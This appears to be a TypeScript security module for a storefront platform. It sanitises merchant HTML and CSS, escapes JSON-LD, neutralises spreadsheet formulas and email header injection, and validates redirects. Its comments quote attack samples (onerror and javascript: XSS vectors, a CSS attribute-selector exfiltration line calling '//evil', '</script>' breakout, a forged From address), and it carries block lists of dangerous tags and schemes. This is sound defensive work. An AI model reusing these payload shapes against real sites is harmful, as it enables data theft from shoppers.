// Sanitizer + CSS scoper for owner-written custom sections (HTML + CSS).
//
// Used in three places, always with the same rules so what the merchant
// previews is what shoppers get:
//   1. save   — app/api/dashboard/[slug]/[resource]/route.ts (resource=theme)
//   2. render — app/s/[storeSlug]/page.tsx (re-sanitized, defence in depth)
//   3. editor — components/theme-editor.tsx live preview
//
// HTML is parsed with a small allowlist tokenizer (not regex tag-stripping,
// which was bypassable via e.g. <img src=x/onerror=...> and entity-encoded
// javascript: URLs). CSS is parsed block-by-block so @media/@supports inner
// selectors are scoped too and @keyframes names are namespaced per section;
// a literal "<" can never survive, so "</style>" breakout is impossible.

import {isPublicHttpUrl,isSafeActionLink} from './url-guard';

export const CUSTOM_HTML_MAX = 20000;
export const CUSTOM_CSS_MAX = 10000;

/** Stable per-section scope class, shared by save/render/preview. */
export function customSectionClass(id: unknown): string {
  const clean = String(id ?? '').replace(/[^a-zA-Z0-9_-]/g, '');
  return 'sv-' + (clean || 'section');
}

/* ------------------------------- HTML ------------------------------- */

const ALLOWED_TAGS = new Set([
  'a', 'abbr', 'article', 'aside', 'audio', 'b', 'blockquote', 'br', 'button',
  'caption', 'cite', 'code', 'data', 'dd', 'details', 'div', 'dl', 'dt', 'em',
  'figcaption', 'figure', 'footer', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
  'header', 'hr', 'i', 'img', 'li', 'main', 'mark', 'nav', 'ol', 'p',
  'picture', 'pre', 'q', 's', 'section', 'small', 'source', 'span', 'strong',
  'sub', 'summary', 'sup', 'table', 'tbody', 'td', 'tfoot', 'th', 'thead',
  'time', 'tr', 'u', 'ul', 'video', 'wbr',
]);
// Dropped together with everything inside them.
const DROP_WITH_CONTENT = new Set([
  'script', 'style', 'iframe', 'object', 'embed', 'form', 'noscript', 'svg',
  'math', 'template', 'title', 'textarea', 'select', 'frame', 'frameset',
  'applet', 'xmp', 'noembed', 'noframes', 'listing',
]);
const VOID_TAGS = new Set(['br', 'hr', 'img', 'source', 'wbr']);
const GLOBAL_ATTRS = new Set(['class', 'id', 'title', 'lang', 'dir', 'style', 'role']);
const TAG_ATTRS: Record<string, Set<string>> = {
  a: new Set(['href', 'target', 'rel', 'download']),
  img: new Set(['src', 'srcset', 'sizes', 'alt', 'width', 'height', 'loading', 'decoding']),
  source: new Set(['src', 'srcset', 'sizes', 'type', 'media']),
  video: new Set(['src', 'poster', 'controls', 'loop', 'muted', 'playsinline', 'preload', 'width', 'height']),
  audio: new Set(['src', 'controls', 'loop', 'muted', 'preload']),
  td: new Set(['colspan', 'rowspan']),
  th: new Set(['colspan', 'rowspan', 'scope']),
  ol: new Set(['start', 'reversed', 'type']),
  li: new Set(['value']),
  time: new Set(['datetime']),
  data: new Set(['value']),
  blockquote: new Set(['cite']),
  q: new Set(['cite']),
  details: new Set(['open']),
  button: new Set(['type', 'disabled']),
};
const BOOLEAN_ATTRS = new Set(['controls', 'loop', 'muted', 'playsinline', 'open', 'reversed', 'disabled', 'download']);
// dec29-next63: class/id were unrestricted, so merchant HTML could borrow
// PLATFORM classes — class="sv-tmodal-backdrop" / "sv-select-menu" /
// "sv-top" are position:fixed in app CSS, the exact viewport overlay /
// clickjacking declarationBlocked refuses in inline styles, now over the
// cart drawer/checkout button; structural classes (sidebar/header/btn…)
// impersonate platform chrome. The sv-* namespace is platform-owned, and
// the structural set below is the globals.css chrome. Merchant classes
// (my-hero…) pass and their scoped CSS still matches them.
const PLATFORM_CLASSES = new Set([
  'announce', 'auth-card', 'auth-wrap', 'badge', 'btn', 'card', 'container',
  'custom-section', 'dash', 'docs', 'footer', 'form-grid', 'grid', 'header',
  'hero', 'icon', 'input', 'kpis', 'logo', 'main', 'nav', 'otp-input',
  'pill', 'price', 'product-card', 'row', 'section', 'sidebar', 'stars',
  'sticky-buy', 'store-hero',
]);
export const isPlatformClass = (tok: string) =>
  /^sv-/i.test(tok) || PLATFORM_CLASSES.has(tok.toLowerCase()) ||
  /^(theme|cardstyle)-/i.test(tok);
// id collision: duplicate platform ids hijack getElementById/anchor
// targets, and named-element ids (location/name/top…) clobber window
// properties for any script reading them bare. Merchant ids pass.
const BLOCKED_IDS = new Set([
  'top', 'root', '__next', 'store-nf-title', 'location', 'name', 'self',
  'window', 'document', 'parent', 'frames', 'opener', 'history',
  'navigator', 'event', 'status', 'closed', 'length', 'origin', 'external',
]);
const isSafeMerchantId = (v: string) =>
  /^[A-Za-z][\w-]*$/.test(v) && !/^sv-/i.test(v) && !BLOCKED_IDS.has(v.toLowerCase());

function decodeEntities(v: string): string {
  return v
    .replace(/&#x([0-9a-fA-F]+);?/g, (_, h) => String.fromCodePoint(parseInt(h, 16) || 0))
    .replace(/&#(\d+);?/g, (_, d) => String.fromCodePoint(parseInt(d, 10) || 0))
    .replace(/&Tab;/gi, '\t').replace(/&NewLine;/gi, '\n').replace(/&colon;/gi, ':');
}

/** Returns a safe URL or null. Scheme check runs on the entity-decoded,
 *  control-character-stripped value, so "&#106;ava\tscript:" cannot slip by. */
function safeUrl(raw: string, opts: { image?: boolean } = {}): string | null {
  const v = decodeEntities(String(raw || '')).trim();
  if (!v) return null;
  const probe = v.replace(/[\u0000-\u0020\u007f]/g, '').toLowerCase();
  if (/^(javascript|vbscript|livescript|mocha):/.test(probe)) return null;
  if (probe.startsWith('data:')) {
    return opts.image && /^data:image\/(png|jpe?g|gif|webp|avif);/.test(probe) ? v : null;
  }
  const scheme = probe.match(/^([a-z][a-z0-9+.-]*):/);
  if (scheme && !['http', 'https', 'mailto', 'tel', 'sms'].includes(scheme[1])) return null;
  // Protocol-relative (//, /\, \/ — backslash counts as slash to the
  // browser) loads off-site under the store's trust; loopback/userinfo
  // http(s) probes shoppers' machines / phishes. Relative, root-relative
  // and #fragment URLs stay allowed.
  if (/^[/\\]{2}/.test(probe)) return null;
  if (scheme && (scheme[1] === 'http' || scheme[1] === 'https') && !isPublicHttpUrl(v)) return null;
  // dec29-next64: mailto/tel/sms were scheme-only — bcc/header-injection
  // mailto and sms:?&body= prefill shipped verbatim in custom sections.
  if (scheme && ['mailto', 'tel', 'sms'].includes(scheme[1]) && !isSafeActionLink(v)) return null;
  return v;
}

function safeSrcset(raw: string): string | null {
  const parts = String(raw || '').split(',').map(p => p.trim()).filter(Boolean);
  const out: string[] = [];
  for (const part of parts) {
    const [url, ...desc] = part.split(/\s+/);
    const ok = safeUrl(url, { image: true });
    if (!ok) return null;
    out.push([ok, ...desc.filter(d => /^[\d.]+[wxh]$/.test(d))].join(' '));
  }
  return out.length ? out.join(', ') : null;
}

/** Probe form of a CSS declaration for security checks only (output keeps the
 *  merchant's original text): comments become a space and CSS escapes are
 *  decoded, because browsers do both before parsing — so
 *  `position:/ ** /fixed` and `position:\66 ixed` must probe as
 *  `position: fixed`, not slip past the fixed-overlay block below. */
/** Linear comment strip (dec30-next97): the lazy regex rescanned to
 *  EOF at every unclosed '/*'. Unclosed comments stay verbatim. */
function stripCssComments(css: string, replacement: string): string {
  let out = '', i = 0;
  for (;;) {
    const start = css.indexOf('/*', i);
    if (start === -1) return out + css.slice(i);
    const end = css.indexOf('*/', start + 2);
    if (end === -1) return out + css.slice(i);
    out += css.slice(i, start) + replacement;
    i = end + 2;
  }
}
function cssProbe(d: string): string {
  return stripCssComments(d, ' ')
    .replace(/\\([0-9a-fA-F]{1,6})\s?/g, (_, h) => {
      const cp = parseInt(h, 16);
      return cp > 0 && cp <= 0x10ffff ? String.fromCodePoint(cp) : '�';
    })
    .replace(/\\([\s\S])/g, '$1')
    .toLowerCase();
}

/** True when a declaration can execute, overlay the viewport, or load an
 *  unsafe URL. Every url() is checked, not just the first — a safe first
 *  background layer must not smuggle a data:text/html second layer. */
function declarationBlocked(d: string): boolean {
  const lower = cssProbe(d).trim();
  if (/expression\s*\(|javascript:|vbscript:|-moz-binding|behavior\s*:/.test(lower)) return true;
  if (/^position\s*:\s*fixed\b/.test(lower)) return true; // no viewport overlay / clickjacking
  // var() indirection: --p:fixed;position:var(--p) computed to the same
  // overlay/z-index the literal checks block. Position/stacking must be
  // literal so they can be audited here.
  if (/^(position|z-index)\s*:[^;]*\bvar\s*\(/.test(lower)) return true;
  // No stacking above platform chrome (cart drawer/modals) from a section.
  const z = /^z-index\s*:\s*(-?\d+)/.exec(lower);
  if (z && Number(z[1]) > 10) return true;
  // No CSS function that loads a URL without url() (exfiltration/tracking).
  if (/image-set\s*\(|cross-fade\s*\(|element\s*\(|paint\s*\(/.test(lower)) return true;
  for (const url of lower.matchAll(/url\s*\(\s*['"]?\s*([^'")]+)/g)) {
    const u = url[1].trim();
    // https / same-origin / data:image only — no http or protocol-relative
    // loads from merchant CSS (mixed content + exfiltration channel).
    if (/^(http:|\/\/)/.test(u)) return true;
    if (!safeUrl(u, { image: true })) return true;
  }
  return false;
}

/** Inline style: drop declarations that can execute or break out. */
export function sanitizeStyleAttr(raw: string): string {
  return splitTopLevel(String(raw || ''), ';')
    .map(d => d.trim())
    .filter(d => {
      if (!d || /[<>]/.test(d)) return false;
      if (declarationBlocked(d)) return false;
      return /^[a-z-]+\s*:/i.test(d) || /^--[a-z0-9-]+\s*:/i.test(d);
    })
    .join('; ');
}

const escapeAttr = (v: string) =>
  v.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

export function sanitizeHtml(html: string): string {
  const input = String(html || '').slice(0, CUSTOM_HTML_MAX);
  let out = '';
  let i = 0;
  const open: string[] = []; // allowed, non-void tags currently open
  let dropDepth = 0;         // >0 while inside a DROP_WITH_CONTENT element
  let dropTag = '';

  while (i < input.length) {
    const lt = input.indexOf('<', i);
    if (lt === -1) { if (!dropDepth) out += input.slice(i); break; }
    if (!dropDepth) out += input.slice(i, lt);

    if (input.startsWith('<!--', lt)) {
      const end = input.indexOf('-->', lt + 4);
      i = end === -1 ? input.length : end + 3;
      continue;
    }
    // Tag must start with a letter (or /letter); otherwise "<" is literal text.
    const m = /^<\s*(\/?)\s*([a-zA-Z][a-zA-Z0-9-]*)/.exec(input.slice(lt, lt + 64));
    if (!m) { if (!dropDepth) out += '&lt;'; i = lt + 1; continue; }
    const closing = m[1] === '/';
    const tag = m[2].toLowerCase();

    // Find the closing ">" respecting quoted attribute values.
    let j = lt + m[0].length, quote = '';
    while (j < input.length) {
      const c = input[j];
      if (quote) { if (c === quote) quote = ''; }
      else if (c === '"' || c === "'") quote = c;
      else if (c === '>') break;
      j++;
    }
    const attrText = input.slice(lt + m[0].length, j);
    i = j < input.length ? j + 1 : input.length;

    if (dropDepth) {
      if (tag === dropTag) dropDepth += closing ? -1 : 1;
      continue;
    }
    if (DROP_WITH_CONTENT.has(tag)) {
      if (!closing && !/\/\s*$/.test(attrText)) { dropDepth = 1; dropTag = tag; }
      continue;
    }
    if (!ALLOWED_TAGS.has(tag)) continue; // unwrap unknown tags, keep children

    if (closing) {
      const idx = open.lastIndexOf(tag);
      if (idx !== -1) { // close it and anything left open inside it
        while (open.length > idx) out += `</${open.pop()}>`;
      }
      continue;
    }

    // Parse attributes: name, optional =value (quoted, unquoted, or
    // slash-separated like src=x/onerror=... — each parsed separately, and
    // on* handlers are simply never on the allowlist).
    const attrs: [string, string][] = [];
    const attrRe = /([a-zA-Z_:][a-zA-Z0-9_.:-]*)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'`=<>]+)))?/g;
    let am: RegExpExecArray | null;
    const seen = new Set<string>();
    while ((am = attrRe.exec(attrText))) {
      const name = am[1].toLowerCase();
      if (seen.has(name)) continue;
      seen.add(name);
      const value = am[2] ?? am[3] ?? am[4] ?? '';
      const allowed = GLOBAL_ATTRS.has(name)
        || (Object.prototype.hasOwnProperty.call(TAG_ATTRS, tag) && TAG_ATTRS[tag].has(name)) ||
        /^data-[a-z0-9-]+$/.test(name) || /^aria-[a-z-]+$/.test(name);
      if (!allowed) continue;
      if (name === 'style') {
        const s = sanitizeStyleAttr(value);
        if (s) attrs.push([name, s]);
      } else if (name === 'class') {
        const toks = value.split(/\s+/).filter(tok => tok && !isPlatformClass(tok));
        if (toks.length) attrs.push([name, toks.join(' ')]);
      } else if (name === 'id') {
        if (isSafeMerchantId(value.trim())) attrs.push([name, value.trim()]);
      } else if (name === 'href' || name === 'cite') {
        const u = safeUrl(value); if (u) attrs.push([name, u]);
      } else if (name === 'src' || name === 'poster') {
        const u = safeUrl(value, { image: tag === 'img' || name === 'poster' });
        if (u) attrs.push([name, u]);
      } else if (name === 'srcset') {
        const u = safeSrcset(value); if (u) attrs.push([name, u]);
      } else if (name === 'target') {
        if (['_blank', '_self', '_parent', '_top'].includes(value)) attrs.push([name, value]);
      } else if (name === 'type' && tag === 'button') {
        attrs.push([name, 'button']); // never submit
      } else if (BOOLEAN_ATTRS.has(name)) {
        attrs.push([name, '']);
      } else {
        attrs.push([name, value]);
      }
    }
    if (tag === 'a' && attrs.some(([n, v]) => n === 'target' && v === '_blank')) {
      // Force noopener/noreferrer even when merchant supplied a rel: an
      // explicit rel="opener" re-enables window.opener (reverse tabnabbing)
      // that browsers otherwise suppress for target="_blank".
      const relIdx = attrs.findIndex(([n]) => n === 'rel');
      const tokens = new Set((relIdx >= 0 ? attrs[relIdx][1] : '')
        .toLowerCase().split(/\s+/)
        .filter(t => t && t !== 'opener' && /^[a-z-]+$/.test(t)));
      tokens.add('noopener');
      tokens.add('noreferrer');
      const rel = [...tokens].join(' ');
      if (relIdx >= 0) attrs[relIdx] = ['rel', rel];
      else attrs.push(['rel', rel]);
    }
    if (tag === 'img' && !attrs.some(([n]) => n === 'loading')) attrs.push(['loading', 'lazy']);

    out += `<${tag}${attrs.map(([n, v]) => BOOLEAN_ATTRS.has(n) ? ` ${n}` : ` ${n}="${escapeAttr(v)}"`).join('')}>`;
    if (!VOID_TAGS.has(tag)) {
      if (/\/\s*$/.test(attrText)) out += `</${tag}>`;
      else open.push(tag);
    }
  }
  while (open.length) out += `</${open.pop()}>`; // balance unclosed tags
  return out;
}

/* -------------------------------- CSS -------------------------------- */

// Split on a delimiter that sits outside (), [] and quotes.
function splitTopLevel(s: string, delim: string): string[] {
  const parts: string[] = [];
  let depth = 0, quote = '', cur = '';
  for (const c of s) {
    if (quote) { cur += c; if (c === quote) quote = ''; continue; }
    if (c === '"' || c === "'") { quote = c; cur += c; continue; }
    if (c === '(' || c === '[') depth++;
    else if (c === ')' || c === ']') depth = Math.max(0, depth - 1);
    if (c === delim && depth === 0) { parts.push(cur); cur = ''; continue; }
    cur += c;
  }
  parts.push(cur);
  return parts;
}

const NEVER = (scope: string) => `.${scope} :not(*)`;
function scopeSelector(sel: string, scope: string): string {
  const s = sel.trim();
  if (!s) return s;
  // Attribute-value selectors + url() backgrounds are the classic CSS
  // exfiltration channel ([value^=a]{background:url(//evil/?a)}). Presence
  // selectors stay; any value test drops the whole selector.
  if (/\[[^\]]*[~|^$*]?=/.test(s)) return NEVER(scope);
  if (s === ':root' || s === 'html' || s === 'body' || s === ':host' || s === '&') return `.${scope}`;
  if (s.startsWith(`.${scope}`) && /[\s>+~.:#[]/.test(s[scope.length + 1] || ' ')) {
    if (new RegExp(`^\\.${scope}(?![\\w-])[^\\s>+~]*\\s*[~+]`).test(s)) return NEVER(scope);
    return s; // already scoped (re-save)
  }
  if (/^(html|body)(?=[\s>+~.:#[])/.test(s)) return s.replace(/^(html|body)/, `.${scope}`);
  const scoped = s.startsWith('&') ? `.${scope}${s.slice(1)}` : `.${scope} ${s}`;
  // Sibling escape: `.sv-x ~ *` / `& + footer` would style elements OUTSIDE
  // the section. Only descendant/child combinators may leave the scope root.
  if (new RegExp(`^\\.${scope}(?![\\w-])[^\\s>+~]*\\s*[~+]`).test(scoped)) return NEVER(scope);
  return scoped;
}

function cleanDeclarations(body: string, keyframes: Map<string, string>): string {
  return splitTopLevel(body, ';')
    .map(d => d.trim())
    .filter(Boolean)
    // CSS nesting: `.a{& ~ footer{...}}` / `.a{~ footer{...}}` styles
    // elements OUTSIDE the section (sibling of the scoped root). A real
    // declaration never carries a brace outside a quoted string
    // (content:"{" stays), so brace-bearing chunks are dropped whole.
    .filter(d => !/[{}]/.test(d.replace(/"(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'/g, '""')))
    // Same probe as inline styles: CSS escapes (\66 ixed) must not smuggle
    // position:fixed past the overlay block in scoped merchant CSS either.
    .filter(d => !declarationBlocked(d))
    .map(d => {
      // Point animation references at the namespaced @keyframes.
      const m = /^(animation(?:-name)?\s*:)([\s\S]+)$/i.exec(d);
      if (!m || !keyframes.size) return d;
      let value = m[2];
      for (const [from, to] of keyframes) {
        value = value.replace(new RegExp(`(?<![\\w-])${from.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}(?![\\w-])`, 'g'), to);
      }
      return m[1] + value;
    })
    .join('; ');
}

// Parse a stylesheet into (prelude, body|null) rules, respecting strings.
function parseRules(css: string): { prelude: string; body: string | null }[] {
  const rules: { prelude: string; body: string | null }[] = [];
  let i = 0;
  while (i < css.length) {
    let prelude = '', quote = '';
    while (i < css.length) {
      const c = css[i];
      if (quote) { prelude += c; if (c === quote) quote = ''; i++; continue; }
      if (c === '"' || c === "'") { quote = c; prelude += c; i++; continue; }
      if (c === '{' || c === ';') break;
      prelude += c; i++;
    }
    // Stray closing brace in a prelude (`} footer{...}`): the old parser
    // kept it, scopeSelector prefixed `.sv-x } footer` and the rule
    // escaped the section entirely, styling the whole page/dashboard.
    // Discard everything up to the last stray `}` — it closed nothing
    // we opened — and scope only what follows it.
    if (prelude.includes('}')) prelude = prelude.slice(prelude.lastIndexOf('}') + 1);
    prelude = prelude.trim();
    if (i >= css.length) { if (prelude) rules.push({ prelude, body: null }); break; }
    if (css[i] === ';') { i++; if (prelude) rules.push({ prelude, body: null }); continue; }
    // css[i] === '{' — consume the balanced block.
    i++;
    let depth = 1, body = '';
    quote = '';
    while (i < css.length && depth > 0) {
      const c = css[i];
      if (quote) { body += c; if (c === quote) quote = ''; i++; continue; }
      if (c === '"' || c === "'") { quote = c; body += c; i++; continue; }
      if (c === '{') depth++;
      else if (c === '}') { depth--; if (depth === 0) { i++; break; } }
      body += c; i++;
    }
    if (prelude) rules.push({ prelude, body });
  }
  return rules;
}

const GROUP_AT_RULES = /^@(media|supports|layer|container|scope|document)\b/i;
const KEYFRAMES_RE = /^@(-[a-z]+-)?keyframes\s+([a-zA-Z_][\w-]*)/i;

function scopeRules(css: string, scope: string, keyframes: Map<string, string>, depth = 0): string {
  const out: string[] = [];
  for (const { prelude, body } of parseRules(css)) {
    if (body === null) continue; // @import/@charset/@namespace statements: dropped
    const kf = KEYFRAMES_RE.exec(prelude);
    if (kf) {
      const name = kf[2];
      const renamed = name.startsWith(`${scope}-`) ? name : `${scope}-${name}`;
      keyframes.set(name, renamed);
      const frames = parseRules(body)
        // Frame preludes are emitted raw: only from/to/percent lists may
        // pass, never a selector smuggled into @keyframes.
        .filter(r => r.body !== null &&
          /^(from|to|\d+(?:\.\d+)?%)(\s*,\s*(from|to|\d+(?:\.\d+)?%))*$/i.test(r.prelude.trim()))
        .map(r => `${r.prelude}{${cleanDeclarations(r.body as string, keyframes)}}`)
        .join('');
      out.push(`@${kf[1] || ''}keyframes ${renamed}{${frames}}`);
      continue;
    }
    if (GROUP_AT_RULES.test(prelude)) {
      // @scope/@document preludes name their own root (body, a URL):
      // unwrap them — inner selectors are already scoped to the section,
      // so the wrapper can only widen where they apply.
      // dec30-next97: group nesting depth was input/9 with the body
      // re-parsed per level (quadratic on @media soup, re-run at every
      // storefront render). Legit CSS nests 1-2 deep; beyond 8 the
      // group drops whole (fail closed).
      if (depth >= 8) continue;
      if (/^@(scope|document)\b/i.test(prelude)) {
        out.push(scopeRules(body, scope, keyframes, depth + 1));
        continue;
      }
      out.push(`${prelude}{${scopeRules(body, scope, keyframes, depth + 1)}}`);
      continue;
    }
    // @font-face dropped: merchant CSS must not load external font files
    // (tracking / CSP bypass). Platform fonts come from the theme picker.
    if (/^@font-face\b/i.test(prelude)) continue;
    if (prelude.startsWith('@')) continue; // unknown at-rule with block: drop
    const selectors = splitTopLevel(prelude, ',').map(s => scopeSelector(s, scope)).join(', ');
    out.push(`${selectors}{${cleanDeclarations(body, keyframes)}}`);
  }
  return out.join('\n');
}

/**
 * Scope merchant CSS under `.scopeClass` so it can only style its own
 * section. Handles @media/@supports nesting and namespaces @keyframes.
 * Idempotent: scoping already-scoped CSS (editor re-save, render after
 * save) returns equivalent CSS instead of double-prefixing selectors.
 */
export function scopeCss(css: string, scopeClass: string): string {
  const scope = String(scopeClass || '').replace(/[^a-zA-Z0-9_-]/g, '') || 'sv-section';
  let s = String(css || '').slice(0, CUSTOM_CSS_MAX);
  s = stripCssComments(s, ''); // comments (linear, dec30-next97)
  s = s.replace(/</g, '');                // "</style>" breakout is impossible
  // First pass collects @keyframes names so animation declarations that
  // appear before the @keyframes rule are rewritten too.
  const keyframes = new Map<string, string>();
  for (const m of s.matchAll(/@(?:-[a-z]+-)?keyframes\s+([a-zA-Z_][\w-]*)/gi)) {
    const name = m[1];
    keyframes.set(name, name.startsWith(`${scope}-`) ? name : `${scope}-${name}`);
  }
  return scopeRules(s, scope, keyframes);
}

export const validPixelId = (v: string) => /^[A-Za-z0-9_-]{4,40}$/.test(String(v || '').trim());

/* --------------------- other output contexts (agent 101) --------------------- */

/** JSON for <script type="application/ld+json">. Plain JSON.stringify lets a
 *  merchant title like "</script><script>…" break out (stored XSS); escape
 *  <, >, & and the JS line separators as \uXXXX — still valid JSON. */
export function safeJsonLd(value: unknown): string {
  return JSON.stringify(value ?? null)
    .replace(/</g, '\\u003c').replace(/>/g, '\\u003e').replace(/&/g, '\\u0026')
    .replace(/\u2028/g, '\\u2028').replace(/\u2029/g, '\\u2029');
}

/** Strip display-spoofing format chars (dec30-next85): bidi overrides/
 *  isolates (U+202A-202E, U+2066-2069 — Trojan-source text reversal),
 *  zero-width space / word joiner / BOM / soft hyphen, and C0/DEL
 *  controls except tab/newline/CR. ZWNJ/ZWJ (U+200C/U+200D) are KEPT:
 *  they are real lettershaping in Urdu/Persian names, not spoofing. */
export function stripDisplaySpoofChars(v: unknown): string {
  return String(v ?? '')
    .replace(/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f\u00ad\u200b\u200e\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff]/g, '');
}

/** Neutralise system markers inside shopper free text (dec30-next85).
 *  Checkout composes order.note as shopper note FIRST, then system
 *  markers ([Subscription: …], [Digital: …], Marketing opt-in: yes,
 *  Cart note: …), and replay binding parses those markers back out of
 *  the stored note — a shopper note forging them bound a selling plan /
 *  marketing flag the original order never had. Marker spellings in
 *  free text lose their bracket/colon so only server-written markers
 *  parse; ordinary bracketed text ([fragile]) is untouched. */
export function neutralizeNoteMarkers(v: unknown): string {
  return stripDisplaySpoofChars(v)
    .replace(/\[\s*(subscription|digital|bundle|discount|member\s+discount|pre-order|cod\s+fee)\b/gi, '($1')
    .replace(/\bmarketing\s+opt-in\s*:/gi, 'Marketing opt-in -')
    .replace(/\bcart\s+note\s*:/gi, 'Cart note -');
}

/** Excel/Sheets-safe CSV cell: always quoted, quotes doubled, and text that
 *  a spreadsheet would run as a formula (= + - @ | %, incl. after leading
 *  spaces/tabs) is neutralised with a leading apostrophe. Real numbers pass
 *  through untouched so totals stay numeric. Use for EVERY export cell.
 *  dec30-next85: display-spoof chars are stripped first (a bidi override
 *  reversed names/amounts in the seller's spreadsheet, and a zero-width
 *  prefix split the formula-starter check); fullwidth formula starters
 *  (＝＋－＠) are neutralised the same way. */
export function csvCell(v: unknown): string {
  let s = typeof v === 'string' ? stripDisplaySpoofChars(v) : String(v ?? '');
  if (typeof v === 'string' && /^[\s\t\r]*[=+\-@|%＝＋－＠｜％]/.test(s)) s = "'" + s;
  return `"${s.replace(/"/g, '""')}"`;
}
export const csvRow = (cells: unknown[]) => cells.map(csvCell).join(',');

/** Strip CR/LF/control chars from values bound for email subjects / headers
 *  (header injection via store name, subject, display name). Bidi
 *  overrides/isolates and zero-width chars go too: a subject or sender
 *  name carrying U+202E renders reversed in the inbox, spoofing the
 *  visible text (Trojan-Source shape) without any control char. */
export function sanitizeHeaderValue(v: unknown, max = 200): string {
  return String(v ?? '')
    .replace(/[\u0000-\u001f\u007f\u200b-\u200f\u202a-\u202e\u2060-\u2064\u2066-\u2069\ufeff]+/g, ' ')
    .replace(/\s+/g, ' ').trim().slice(0, max);
}

/** Display name for a From header. sanitizeHeaderValue alone left the
 *  address-list metacharacters: a seller fromName of
 *  `x" <evil@example.com>, "y` broke out of the quoted string (and the
 *  unquoted Resend form) into a second, attacker-chosen From address.
 *  Strip every char that can start an address/comment/group here;
 *  ordinary store names (apostrophes, &, -) pass through. */
export function sanitizeDisplayName(v: unknown, max = 80): string {
  return sanitizeHeaderValue(v, max).replace(/["\\<>,;:@()[\]]/g, ' ')
    .replace(/\s+/g, ' ').trim().slice(0, max);
}

/** Only same-site absolute paths may be used as a post-login redirect target
 *  (the `next` parameter). Rejects protocol-relative //evil.com, backslash
 *  /\evil.com, schemes, whitespace/control-char tricks, encoded separators
 *  in the first segment (/%2f…, /%5c…), dot segments that URL-normalise
 *  into a //host path (/..//evil.com, /%2e%2e//evil.com), over-long values
 *  (never silently truncate into a different target) and auth pages
 *  themselves, so a crafted next can neither leave the site nor loop
 *  back through /login, /signup or /owner-login. */
export function safeInternalPath(v: unknown, fallback = '/dashboard'): string {
  if (typeof v !== 'string' || v.length === 0 || v.length > 500) return fallback;
  const s = v;
  if (!s.startsWith('/') || s.startsWith('//') ||
      /[\u0000-\u0020\u007f\\]/.test(s)) return fallback;
  const path = s.split(/[?#]/)[0];
  // Encoded separator/dot opening the path, or any dot segment (raw or
  // %-encoded): browsers/proxies may normalise these into //host.
  if (/^\/%(2f|5c|2e)/i.test(path)) return fallback;
  if (path.split('/').some(seg => /^(?:\.|%2e){1,2}$/i.test(seg))) return fallback;
  if (/^\/(?:login|signup|owner-login)(?:\/|\?|#|$)/.test(s)) return fallback;
  return s;
}
